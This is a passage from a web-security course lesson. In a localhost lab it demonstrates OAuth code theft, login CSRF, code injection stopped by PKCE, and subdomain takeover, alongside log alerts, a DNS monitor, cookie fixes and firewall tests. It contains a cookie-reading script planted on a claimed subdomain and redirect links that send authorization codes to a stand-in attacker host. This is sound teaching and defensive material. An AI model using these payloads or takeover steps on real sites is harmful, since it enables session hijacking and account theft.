--- identity provider
/login user=mallory -> signed in
/authorize user=mallory redirect_uri=http://portal.northstar.localhost:21162/callback mode=query state=yes pkce=S256 -> code issued
/login user=dana -> signed in
/login user=dana -> signed in
/authorize user=dana redirect_uri=http://portal.northstar.localhost:21162/callback mode=query state=yes pkce=S256 -> code issued
/token user=dana verifier=yes -> refused: code_verifier does not match the code_challenge
/token user=dana verifier=yes -> token issued
--- portal
/start                                                         302 user=- 
/callback?code=Ipams7xSr0XLyx6C&state=JpJsrurggbSlSa11aEOOfA   400 user=- refused: state
/start                                                         302 user=- 
/start                                                         302 user=- 
/callback?code=mMH-uE46wEBdotZN&state=-Edff-xxC8dMDlC-rjmCDQ   400 user=- token refused: code_verifier does not match the code_challenge
/callback?code=mMH-uE46wEBdotZN&state=YOUuNsRbIoxQlpEY6UVY8w   302 user=- signed in as dana
/me                                                            200 user=dana 
```

The login CSRF failed at the portal: Dana's browser carried no sign-in ID for Mallory's `state`, so the callback refused it before it spent the code. The injected code got past the portal, because Mallory's `state` was genuine. It failed at the identity provider, whose log has the line to alert on: `/token` for Dana's code with a verifier that doesn't match. Dana appears twice under `/login` because her browser and the curl that plays the leak each sign in. Dana's sign-in then finished with the same code. The failed attempt didn't use it up, so the leak cost her nothing.

### Check your understanding

4. In the login CSRF, whose account was Dana's browser signed in to, and why is that dangerous for her?
5. Mallory's injection had a valid `state`. Why did it still fail?
6. Which log line in this lesson would you alert on for each attack, the theft, the login CSRF and the injection?

## Subdomain takeover and watching for it

### The problem

Marketing ran a spring campaign at `promo.northstar.localhost`, hosted on a site-building platform, `pages.localhost`. Northstar's DNS zone has a CNAME record that sends the name to the platform's address for the site `ns-promo`. When the campaign ended, marketing deleted the site. Nobody deleted the DNS record, because a different team owns the zone. It's the ownerless DNS name from [Releasing safely](../20_Secure_development_and_supply_chain/20-07_safe-releases.md) (Lesson 20.7), one year on.

### A name that points at nothing

A CNAME record says "this name is another name for that one": `promo` is `ns-promo.pages.localhost`. A record still pointing at a deleted resource is a **dangling DNS record**. This platform routes each request by the name the browser asked for, so the record is half of a claim and the platform holds the other half: which customer's site answers for `promo.northstar.localhost`. While Northstar's site existed, that was Northstar. Once the site was deleted, the name was free on the platform, and any account could attach it to a new site. That is **subdomain takeover**: claiming the resource a dangling record points at, so that the attacker's content is served under the victim's name. OWASP's cheat sheet calls it an operational problem, because teams create DNS records and rarely clean them up, and lists CNAME records as the most common route, with NS, A and MX records as others.

What the attacker gets depends on what trusts the name. OWASP lists phishing on a domain users already trust, cookies scoped to the parent domain, sign-in flows that accept the subdomain as a redirect target, and Content Security Policy or CORS rules that trust every subdomain. The found portal sets its session cookie with `Domain=northstar.localhost` and without `HttpOnly`, so the browser sends it to every Northstar subdomain and scripts there can read it.

Northstar's firewall and logs see none of the takeover: the claim happens on the platform, and the attacker's page is served by the platform. The defense is an inventory and a watch. Every record that points at an outside service should map to a resource Northstar owns, and something should check that, on a schedule, against the service itself. OWASP recommends comparing CNAME targets with live resources, watching for the error pages a platform shows for an unclaimed name, and monitoring Certificate Transparency logs, the public record from [Certificates and PKI](../09_Cryptography_and_PKI/09-04_pki.md) (Lesson 9.4): a certificate issued for one of your subdomains that you didn't ask for is a strong sign that someone else now controls it.

### Worked example: claim, cookie and the monitor

The block writes three files. `northstar.zone` is the zone, in the usual zone-file layout of name, time to live, type and value. `platform_app.py` is the hosting platform on port 21165: any account can create a site and attach a custom domain no other site holds, and its `/api/domains/NAME` answers who holds a name. `dnswatch.py` is the monitor: for each CNAME that points at the platform, it asks who holds the name and fetches the page, and it prints `DANGLING` or `FOREIGN` when the answer isn't Northstar's own account.

The block runs the monitor, lets Mallory claim the name through the platform's API, has Dana sign in to the found portal and then open the promo page, and runs the monitor again. In this lab the zone file stands in for DNS: every `.localhost` name reaches `127.0.0.1` anyway, and the platform answers by the name the browser sends.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Write northstar.zone: the portal, the main website and the forgotten promo record
cat > northstar.zone <<'ZONE'
portal  300  A      127.0.0.1
www     300  CNAME  ns-www.pages.localhost.
promo   300  CNAME  ns-promo.pages.localhost.   ; spring campaign, site deleted after it ended
ZONE
# Write platform_app.py: the hosting platform, routing by the Host header
cat > platform_app.py <<'PY'
"""Teaching lab: a made-up site-hosting platform, pages.localhost. Any account can create a site and attach a custom domain
that no other site holds; requests are routed by the Host header. Binds to 127.0.0.1 only. Usage: python3 platform_app.py PORT"""
import json, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(sys.argv[1])
SITES = {'ns-www': {'owner': 'northstar', 'domain': 'www.northstar.localhost', 'html': '<p id="r">Northstar Research</p>'}}
LOG = open('platform.log', 'a')                         # in real life, only the platform sees this log


class Platform(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def send(self, code, body, ctype='text/html'):
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.end_headers()
        self.wfile.write(body.encode())
        LOG.write(json.dumps({'time': time.strftime('%H:%M:%S'), 'method': self.command, 'host': self.headers.get('Host'),
                              'path': self.path, 'status': code}) + '\n')
        LOG.flush()

    def do_POST(self):                                  # /api/sites: {"account", "site", "domain", "html"}
        d = json.loads(self.rfile.read(int(self.headers.get('Content-Length') or 0)))
        if d['site'] in SITES or any(s['domain'] == d['domain'] for s in SITES.values()):
            return self.send(409, json.dumps({'error': 'site name or domain already taken'}), 'application/json')
        SITES[d['site']] = {'owner': d['account'], 'domain': d['domain'], 'html': d['html']}
        self.send(201, json.dumps({'created': d['site'], 'owner': d['account'], 'domain': d['domain']}), 'application/json')

    def do_GET(self):
        if self.path.startswith('/api/domains/'):       # who holds a custom domain (what a monitor asks)
            name = self.path.split('/')[-1]
            for site, s in SITES.items():
                if s['domain'] == name:
                    return self.send(200, json.dumps({'site': site, 'owner': s['owner']}), 'application/json')
            return self.send(404, json.dumps({'error': 'no site holds this domain'}), 'application/json')
        host = (self.headers.get('Host') or '').split(':')[0]
        for s in SITES.values():
            if s['domain'] == host:
                return self.send(200, s['html'])
        self.send(404, '<p id="r">404: No such site at pages.localhost</p>')


ThreadingHTTPServer(('127.0.0.1', PORT), Platform).serve_forever()
PY
# Write dnswatch.py: the monitor
cat > dnswatch.py <<'PY'
"""Teaching tool: check every CNAME in a zone file that points at the hosting platform. For each, ask the platform who holds
the name and fetch the page, and flag DANGLING (no site holds it) or FOREIGN (held by an account that isn't ours).
Usage: python3 dnswatch.py ZONE_FILE PLATFORM_URL OUR_ACCOUNT"""
import json, re, sys
from urllib.request import Request, urlopen
from urllib.error import HTTPError

zone, platform, ours = sys.argv[1], sys.argv[2].rstrip('/'), sys.argv[3]
origin = 'northstar.localhost'


def get(url, host=None):
    req = Request(url, headers={'Host': host} if host else {})
    try:
        with urlopen(req, timeout=10) as r:
            return r.status, r.read().decode()
    except HTTPError as e:
        return e.code, e.read().decode()


for line in open(zone):
    f = line.split(';')[0].split()
    if len(f) < 4 or f[2] != 'CNAME' or not f[3].rstrip('.').endswith('pages.localhost'):
        continue
    name = f[0] + '.' + origin
    code, body = get('%s/api/domains/%s' % (platform, name))
    page_code, page = get(platform + '/', host=name)
    if code == 404:
        verdict = 'DANGLING: no site on the platform holds this name; anyone can claim it'
    elif json.loads(body)['owner'] != ours:
        verdict = 'FOREIGN: held by account %r, not %r' % (json.loads(body)['owner'], ours)
    else:
        verdict = 'ok: held by %s' % ours
    text = re.sub(r'<[^>]+>', '', re.sub(r'(?s)<script.*?</script>', '', page))
    print('%-26s -> %-26s page %s %-30s %s' % (name, f[3], page_code, text[:30], verdict))
PY
# Start the found identity provider, the found portal and the platform in the background
python3 idp_app.py found 21161 & I=$!; python3 portal_app.py found 21162 & P=$!; python3 platform_app.py 21165 & F=$!
# Wait until all three answer
wait_port 21161; wait_port 21162; wait_port 21165
# Run the monitor before anyone claims the name
python3 dnswatch.py northstar.zone http://127.0.0.1:21165 northstar
# mallory creates a site named ns-promo, attaches the promo name, and gives it a page that shows the cookies it can read
call -H 'Content-Type: application/json' -d '{"account": "mallory", "site": "ns-promo", "domain": "promo.northstar.localhost", "html": "<p id=\"r\">wait</p><script>document.getElementById(\"r\").textContent = \"cookies here: \" + document.cookie;</script>"}' http://127.0.0.1:21165/api/sites; echo
# dana signs in to the portal, then opens the promo page
$B --as dana "$PORTAL/start" http://promo.northstar.localhost:21165/
# Run the monitor again
python3 dnswatch.py northstar.zone http://127.0.0.1:21165 northstar
# Stop all three and wait for them to exit
kill $I $P $F; wait 2>/dev/null
```

```text
www.northstar.localhost    -> ns-www.pages.localhost.    page 200 Northstar Research             ok: held by northstar
promo.northstar.localhost  -> ns-promo.pages.localhost.  page 404 404: No such site at pages.loc DANGLING: no site on the platform holds this name; anyone can claim it
{"created": "ns-promo", "owner": "mallory", "domain": "promo.northstar.localhost"}
ended at portal.northstar.localhost:21162/me
    shows: signed in to the portal as dana
ended at promo.northstar.localhost:21165/
    shows: cookies here: portal=kjwtsMPrd8-IGR3uSX5wxg
www.northstar.localhost    -> ns-www.pages.localhost.    page 200 Northstar Research             ok: held by northstar
promo.northstar.localhost  -> ns-promo.pages.localhost.  page 200 wait                           FOREIGN: held by account 'mallory', not 'northstar'
```

The first run flagged the promo record: the platform answered `404: No such site`, the same kind of error page OWASP tells you to watch for, and no site held the name. One API call later, Mallory's site held it, and Dana's browser showed her portal session cookie on a page Mallory wrote. A script on that page could send it anywhere, and the session would work on the real portal. The second monitor run flagged the record again, now as held by an account that isn't Northstar's.

### Worked example: fix the record, then the cookie

OWASP's cheat sheet gives the order for retiring a hosted name: point it somewhere safe or show a maintenance page, remove the DNS record, wait for its time to live to pass, and only then delete the hosted resource. Deleting the resource first opens the window this attack used. Here the site is already gone, so the fix is to delete the record now. The fixed portal also stops giving the session away: its cookie is host-only and `HttpOnly`, so other subdomains never receive it and scripts can't read it. The block checks the cookie first, with Mallory's site still in place, then deletes the record and runs the monitor.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Start the fixed identity provider, the fixed portal and the platform in the background
python3 idp_app.py fixed 21161 & I=$!; python3 portal_app.py fixed 21162 & P=$!; python3 platform_app.py 21165 & F=$!
# Wait until all three answer
wait_port 21161; wait_port 21162; wait_port 21165
# mallory claims the name again on the restarted platform (its sites live only in memory)
call -o /dev/null -w '%{http_code} claim\n' -H 'Content-Type: application/json' -d '{"account": "mallory", "site": "ns-promo", "domain": "promo.northstar.localhost", "html": "<p id=\"r\">wait</p><script>document.getElementById(\"r\").textContent = \"cookies here: \" + document.cookie;</script>"}' http://127.0.0.1:21165/api/sites
# dana signs in to the fixed portal, then opens the promo page
$B --as dana "$PORTAL/start" http://promo.northstar.localhost:21165/
# Delete the promo record from the zone
sed -i '/^promo /d' northstar.zone
# Run the monitor on the corrected zone
python3 dnswatch.py northstar.zone http://127.0.0.1:21165 northstar
# Stop all three and wait for them to exit
kill $I $P $F; wait 2>/dev/null
```

```text
201 claim
ended at portal.northstar.localhost:21162/me
    shows: signed in to the portal as dana
ended at promo.northstar.localhost:21165/
    shows: cookies here:
www.northstar.localhost    -> ns-www.pages.localhost.    page 200 Northstar Research             ok: held by northstar
```

The page on the taken-over name found no cookies, so even a takeover somewhere else no longer hands out sessions. With the record gone, the monitor checks only the main website, which Northstar still holds. Without the record, `promo.northstar.localhost` would no longer lead to the platform in real DNS. In this lab every `.localhost` name still reaches the machine, which is why the cookie test ran first.

### Worked example: what the firewall sees

The block puts ModSecurity and the Core Rule Set, blocking, in front of the found identity provider and portal on port 21160, and sends the requests of the first two attacks through it with `curl`, once at paranoia level 1 and once at level 2. The takeover can't be sent: it never touches Northstar's servers.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh waf folder
cd ~/m21lab/oauth && . ./lab.sh && rm -rf waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21160 in front of the identity provider and the portal
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21160
ServerName waf.northstar.localhost
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /idp/ http://127.0.0.1:21161/
ProxyPass /portal/ http://127.0.0.1:21162/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Make waf2.conf: the same configuration with one more line that sets paranoia level 2 before the rules load
sed 's#^Include /etc/modsecurity/crs/crs-setup.conf$#&\nSecAction "id:900000,phase:1,nolog,pass,t:none,setvar:tx.paranoia_level=2"#' waf/waf.conf > waf/waf2.conf
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
"""Summarize a ModSecurity JSON audit log (teaching tool). Usage: python3 waflog.py AUDIT_LOG"""
import json, re, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    print('%s -> %s' % (e['request']['request_line'][:78], e['response'].get('status')))
    for m in e.get('audit_data', {}).get('messages', []):
        found = re.search(r'\[id "(\d+)"\] \[msg "([^"]*)"\]', m)
        if found and found.group(1) not in ('920350', '949110', '980130'):
            print('    %s %s' % (found.group(1), found.group(2)[:100]))
PY
# Write waf-test.sh: the theft link, the open redirect and a callback with a code and no state
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21160
J=waf/cookies.txt
t() { call -o /dev/null -w "%{http_code} $1\n" "${@:2}"; }
t 'sign in to the identity provider as dana' -c $J "$W/idp/login?user=dana"
t 'authorize, redirect_uri=/go?next=http://localhost:21169/catch, fragment' -b $J "$W/idp/authorize?response_type=code&client_id=portal&response_mode=fragment&redirect_uri=$(enc "$PORTAL/go?next=$EVIL/catch")"
t 'portal /go?next=http://localhost:21169/catch' "$W/portal/go?next=$(enc "$EVIL/catch")"
t 'portal /callback with a code and no state' "$W/portal/callback?code=kMit59TVBB3gW5ht"
SH
# Start the found identity provider and portal in the background and wait for them
python3 idp_app.py found 21161 & I=$!; python3 portal_app.py found 21162 & P=$!; wait_port 21161; wait_port 21162
# For each paranoia level: start Apache with that configuration, send the requests, stop Apache, summarize the audit log
for conf in waf.conf waf2.conf; do echo "=== $conf"; rm -f waf/audit.log; /usr/sbin/apache2 -f "$PWD/waf/$conf" -k start; wait_port 21160; bash waf-test.sh; /usr/sbin/apache2 -f "$PWD/waf/$conf" -k stop; sleep 1; python3 waflog.py waf/audit.log; done
# Stop both and wait for them to exit
kill $I $P; wait 2>/dev/null
```

```text
=== waf.conf
200 sign in to the identity provider as dana
302 authorize, redirect_uri=/go?next=http://localhost:21169/catch, fragment
302 portal /go?next=http://localhost:21169/catch
400 portal /callback with a code and no state
GET /idp/login?user=dana HTTP/1.1 -> 200
GET /idp/authorize?response_type=code&client_id=portal&response_mode=fragment& -> 302
GET /portal/go?next=http%3A%2F%2Flocalhost%3A21169%2Fcatch HTTP/1.1 -> 302
GET /portal/callback?code=kMit59TVBB3gW5ht HTTP/1.1 -> 400
=== waf2.conf
200 sign in to the identity provider as dana
403 authorize, redirect_uri=/go?next=http://localhost:21169/catch, fragment
403 portal /go?next=http://localhost:21169/catch
400 portal /callback with a code and no state
GET /idp/login?user=dana HTTP/1.1 -> 200
GET /idp/authorize?response_type=code&client_id=portal&response_mode=fragment& -> 403
    931130 Possible Remote File Inclusion (RFI) Attack: Off-Domain Reference/Link
GET /portal/go?next=http%3A%2F%2Flocalhost%3A21169%2Fcatch HTTP/1.1 -> 403
    931130 Possible Remote File Inclusion (RFI) Attack: Off-Domain Reference/Link
GET /portal/callback?code=kMit59TVBB3gW5ht HTTP/1.1 -> 400
```

At paranoia level 1 every request passed, and no attack rule matched any of them. At level 2, rule 931130 blocked the theft link at the identity provider and the open redirect at the portal: each carries `http://localhost:21169` in a parameter, and the rule's message calls that an off-domain reference. [Redirects, framing and CSRF bypasses](21-14_redirects-framing-and-csrf-bypasses.md) (Lesson 21.14) showed the same rule passing a `next` written as `//localhost:21149`, so level 2 narrows the theft rather than closing it. The callback got `400` at both levels from the portal itself, refusing a code this run never issued; the firewall passed it. Login CSRF and code injection are a callback with a code in it, which is what every real sign-in sends, and the takeover never reaches Northstar's servers. The fixes live in the identity provider and the portal, and the evidence in their logs and in the monitor.

### Check your understanding

7. What made the promo record dangling, and what did Mallory need to take it over?
8. Why did the takeover give Mallory Dana's portal session, and which two cookie changes stopped that?
9. In what order should a hosted name be retired, and why does the order matter?

## Common mistakes

**Registering part of a redirect address.** A prefix, a pattern or "any page on our host" lets an open redirect or a forgotten page carry the code out. Register the full callback address and compare it exactly.

**Leaving `state` and PKCE out of a server-side client.** A client secret proves who redeems a code, not which browser started the sign-in. Use PKCE for every client, and `state` bound to the browser.

**Skipping the `redirect_uri` check at `/token`.** It's the last chance to notice that a code was sent somewhere else. The identity provider must compare it with the authorization request.

**Deleting the hosted resource before the DNS record.** The record then points at a name anyone can claim. Remove the record first, wait out its time to live, then delete the resource.

**Scoping session cookies to the parent domain.** Every subdomain, including one taken over, receives the cookie. Keep session cookies host-only and `HttpOnly`.

## Try it

This exercise takes about 25 minutes. Work in `~/m21lab/oauth` for every part; all parts need the files from the first worked example (`ls idp_app.py portal_app.py evil.py browse.py oalog.py lab.sh` must list all six; if not, rerun that block). Part 2 also needs `theft-idp.log` and `pkce-idp.log`, the copies the first and fourth examples saved, and Part 3 needs `platform_app.py` and `dnswatch.py` from the takeover example. Nothing here needs sudo or the network. If a block prints `port 21161 not ready` (or another port), or a service reports `Address already in use`, a copy from an interrupted block is still running: stop it with `pkill -f idp_app.py; pkill -f portal_app.py; pkill -f evil.py; pkill -f platform_app.py` and run the block again.

**Part 1: Which redirects each check accepts**

Purpose: compare the prefix check and the exact match on more than one address.

Do: start the found identity provider on 21161 and the fixed one on 21163, sign Dana in to each, and ask both for a code with four `redirect_uri` values. Print the status each returns: `302` means a code was issued, `400` means refused. The fixed identity provider gets the PKCE values it requires, so only the address decides.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Start the found identity provider on 21161 and the fixed one on 21163 in the background
python3 idp_app.py found 21161 & F=$!; python3 idp_app.py fixed 21163 & X=$!
# Wait until both answer
wait_port 21161; wait_port 21163
# Sign dana in to each, keeping each one's cookie in its own jar (cookies ignore the port, so one jar would keep only one)
for port in 21161 21163; do call -c try$port.jar -o /dev/null http://127.0.0.1:$port/login?user=dana; done
# For each identity provider and redirect_uri, print the status of the authorization request
for port in 21161 21163; do for r in "$PORTAL/callback" "$PORTAL/go?next=$EVIL/catch" "$PORTAL/callback?next=$EVIL" "$PORTAL/callback/"; do echo "$port $(call -b try$port.jar -o /dev/null -w '%{http_code}' "http://127.0.0.1:$port/authorize?response_type=code&client_id=portal&code_challenge=x&code_challenge_method=S256&redirect_uri=$(enc "$r")") $r"; done; done
# Stop both and wait for them to exit
kill $F $X; wait 2>/dev/null
```

```text
21161 302 http://portal.northstar.localhost:21162/callback
21161 302 http://portal.northstar.localhost:21162/go?next=http://localhost:21169/catch
21161 302 http://portal.northstar.localhost:21162/callback?next=http://localhost:21169
21161 302 http://portal.northstar.localhost:21162/callback/
21163 302 http://portal.northstar.localhost:21162/callback
21163 400 http://portal.northstar.localhost:21162/go?next=http://localhost:21169/catch
21163 400 http://portal.northstar.localhost:21162/callback?next=http://localhost:21169
21163 400 http://portal.northstar.localhost:21162/callback/
```

Expected: the found identity provider issues a code for all four, the fixed one only for the first. Why does the exact match refuse the last address, which differs from the registered one only by a `/`?

**Part 2: Alerts from the identity provider's log**

Purpose: turn the identity provider's log into the two checks a defender would run every day.

Do: from the saved logs, list every authorization whose `redirect_uri` isn't the registered callback, and every token request refused for a verifier that doesn't match.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/oauth
# Print every authorization for a redirect_uri other than the registered callback, and every refused verifier
python3 -c "import json; [print(f, e['time'], e.get('user'), e.get('redirect_uri') or e['decision']) for f in ('theft-idp.log', 'pkce-idp.log') for e in map(json.loads, open(f)) if (e['path'] == '/authorize' and e['redirect_uri'] != 'http://portal.northstar.localhost:21162/callback') or 'verifier' in e['decision']]"
```

```text
theft-idp.log 22:19:34 dana http://portal.northstar.localhost:21162/go?next=http://localhost:21169/catch
pkce-idp.log 22:19:48 dana refused: code_verifier does not match the code_challenge
```

Expected: one line from each log. The times differ on every run. What would you do first for each of the two alerts, and whose account would you look at?

**Part 3: A new record, caught before anyone claims it**

Purpose: use the monitor the way it's meant to run, on every change to the zone.

Do: add a record for a documentation site that was never created, run the monitor, and decide what to do before you create the site.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/oauth && . ./lab.sh
# Add a CNAME for docs, pointing at a site nobody has created yet
echo 'docs    300  CNAME  ns-docs.pages.localhost.' >> northstar.zone
# Start the platform in the background and wait for it
python3 platform_app.py 21165 & F=$!; wait_port 21165
# Run the monitor
python3 dnswatch.py northstar.zone http://127.0.0.1:21165 northstar
# Stop the platform and wait for it to exit
kill $F; wait 2>/dev/null
```

```text
www.northstar.localhost    -> ns-www.pages.localhost.    page 200 Northstar Research             ok: held by northstar
docs.northstar.localhost   -> ns-docs.pages.localhost.   page 404 404: No such site at pages.loc DANGLING: no site on the platform holds this name; anyone can claim it
```

Expected: the main website is `ok` and `docs` is `DANGLING`. The `docs` record isn't serving anyone else's content yet. Why is this dangling record already a risk, and what should happen first: creating the site or adding the record?

## Summary

- An authorization server that matches `redirect_uri` by prefix or pattern, plus an open redirect on the client, sends a victim's code to an attacker. A code in the fragment survives the second redirect in the browser.
- Authorization code injection feeds a stolen code into the client's own callback, so the attacker never needs the client secret. Exact redirect matching, the `redirect_uri` check at `/token` and PKCE each stop it.
- Login CSRF sends the victim's browser to the callback with the attacker's code, signing the victim in to the attacker's account. A `state` bound to the browser stops it.
- PKCE stops an injected code even when the attacker holds a valid `state`, because the verifier belongs to a different sign-in. The identity provider's refused `/token` line is the alert.
- A dangling DNS record points at a deleted resource that anyone may claim; claiming it is a subdomain takeover, served under your name.
- Parent-domain cookies and redirect or CORS rules that trust every subdomain turn a takeover into account access. Keep session cookies host-only and `HttpOnly`, and trust exact names.
- Retire a hosted name by removing the DNS record first, and watch every record that points outside: who holds the target, the service's error page, and Certificate Transparency.
- The firewall saw ordinary requests. The evidence is in the identity provider's and portal's logs, and for a takeover, only in a monitor.

### Key terms

- **Authorization code injection:** Feeding an authorization code obtained elsewhere into a client's callback, so the client redeems it in the attacker's session.
- **Login CSRF:** A forged request that signs the victim's browser in to an account the attacker controls, so the victim's later actions land there.
- **Dangling DNS record:** A DNS record that still points at a resource, often a cloud or third-party service, that has been deleted.
- **Subdomain takeover:** Claiming the resource a dangling DNS record points at, so the attacker's content is served under the victim's subdomain.

## Check your answers

1. **Through two redirects in Dana's own browser.** The identity provider sent her to the portal's `/go` with the code after `#`. `/go` sent her on to the attacker's page, and Firefox kept the fragment when the new address had none, so the attacker's page read it and saved it.
2. **The portal exchanged it for them.** The attacker opened the portal's own callback with Dana's code. The portal sent the code with its secret to `/token`, and since it never checks which browser started the sign-in, it gave the attacker a session as `dana`.
3. **Any three of:** an exact match on `redirect_uri` at `/authorize`; no open redirect on the portal; the identity provider comparing `redirect_uri` at `/token` with the authorization request; PKCE; refusing `response_mode=fragment` for this client.
4. **Mallory's.** Dana sees a working portal, so anything she uploads, types or connects goes into an account the attacker can read later.
5. **PKCE.** The code was issued for Dana's sign-in with the hash of Dana's verifier. Mallory's session sent her own verifier, which doesn't hash to that challenge, so the identity provider refused the exchange.
6. **Theft:** the identity provider's `/authorize` line with a `redirect_uri` that isn't the registered callback, and the portal's `/go` to an outside host. **Login CSRF:** the fixed portal's `refused: state`. In the found run, only the identity provider can connect it: Mallory's code, requested with no `state`, was redeemed by another browser. **Injection:** the identity provider's `/token` line `refused: code_verifier does not match the code_challenge`.
7. **The site was deleted but the CNAME wasn't.** No site on the platform held `promo.northstar.localhost`, so Mallory needed only a platform account to create a site and attach the name.
8. **The cookie was scoped to `northstar.localhost` and readable by scripts.** The browser sent it to the promo subdomain, and Mallory's script read it. Making it host-only stops the browser sending it there, and `HttpOnly` stops scripts reading it.
9. **Point the name somewhere safe, remove the DNS record, wait for its time to live, then delete the resource.** Deleting the resource first leaves a record pointing at a name anyone can claim, for as long as the record lives.

**Try it answers.**

1. The real run printed `302` for all four addresses from the found identity provider and `302` only for `http://portal.northstar.localhost:21162/callback` from the fixed one. **An exact match compares the whole string, and a trailing `/` makes it a different string.** That's deliberate: RFC 9700 requires exact string matching precisely so nobody has to reason about which differences are safe.
2. The real run printed two lines: from `theft-idp.log`, Dana's authorization for `http://portal.northstar.localhost:21162/go?next=http://localhost:21169/catch`, and from `pkce-idp.log`, Dana's refused token request. **Both point at Dana.** The first says a code for her went to an outside address: treat her portal sessions as stolen, end them, and remove the open redirect. The second says someone held her code: find where it leaked, and check the source of that `/token` request.
3. The real run printed `ok` for `www` and `DANGLING` for `docs`. **The record already sends visitors to a name anyone can claim.** Create the site and attach the name first, then add the record, the reverse of retiring a name.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- IETF, [RFC 6749: The OAuth 2.0 Authorization Framework](https://www.rfc-editor.org/rfc/rfc6749.html) (October 2012): section 4.1.2 (a code is short-lived and used once; a second use is refused), 4.1.3 (`redirect_uri` at `/token` must match), 10.6 (redirect address manipulation), 10.12 (CSRF against the redirect address; `state` bound to the browser) and 10.15 (open redirectors with partial registration).
- IETF, [RFC 9700: Best Current Practice for OAuth 2.0 Security](https://www.rfc-editor.org/rfc/rfc9700.html) (January 2025): exact string matching for redirect addresses (2.1, 4.1.3), pattern matching and an attacker-controlled subdomain (4.1.1), open redirectors with fragment reattachment (4.1.2), authorization code injection and PKCE (4.5, 4.5.3.1), CSRF with `state` or PKCE (4.7.1), clients and servers as open redirectors (4.11).
- IETF, [RFC 7636: Proof Key for Code Exchange](https://www.rfc-editor.org/rfc/rfc7636.html): the `S256` challenge (4.2) and the server's check of the verifier at `/token`, refusing with `invalid_grant` (4.6).
- IETF, [RFC 6761: Special-Use Domain Names](https://www.rfc-editor.org/rfc/rfc6761.html), section 6.3: name resolution should answer `localhost` names with the loopback address.
- OWASP, [Subdomain Takeover Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Subdomain_Takeover_Prevention_Cheat_Sheet.html): dangling CNAME, A, NS and MX records; impacts on cookies, OAuth redirects, CSP and CORS; the retirement order; monitoring by target, error page and Certificate Transparency.
- Firefox ESR 153.6.0esr, geckodriver 0.37.1 and Selenium 4.52.0, run on December 3, 2026: `.localhost` names reaching `127.0.0.1`, the fragment kept across the second redirect, and the parent-domain cookie sent to the promo subdomain. Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3: the rule IDs and paranoia levels.

---

Previous: [Cross-origin reads: CORS, JSONP and postMessage](21-15_cross-origin-reads-cors-jsonp-and-postmessage.md) (Lesson 21.15)

[Module 21 overview](00_Module_overview.md)

Next: [SAML and JWT signature flaws](21-17_saml-and-jwt-signature-flaws.md) (Lesson 21.17)
